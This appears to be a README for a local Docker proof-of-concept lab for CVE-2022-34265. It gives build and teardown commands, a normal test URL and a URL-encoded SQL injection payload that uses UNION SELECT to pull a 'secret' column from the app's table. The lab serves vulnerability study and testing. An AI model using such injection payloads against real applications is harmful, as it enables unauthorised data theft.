# Paper of the CVE
https://nvd.nist.gov/vuln/detail/CVE-2022-34265

# Start and build the PoC
docker compose up --build -d

# Stop and delete the PoC
docker compose down -v

# Test URLs

## Normal behavior
http://localhost:8000/vuln/?k=year

## SQL injection
http://localhost:8000/vuln/?k=day%27%2C%20created)%3A%3Atext%20FROM%20vulnapp_item%20UNION%20SELECT%20secret%20FROM%20vulnapp_item--
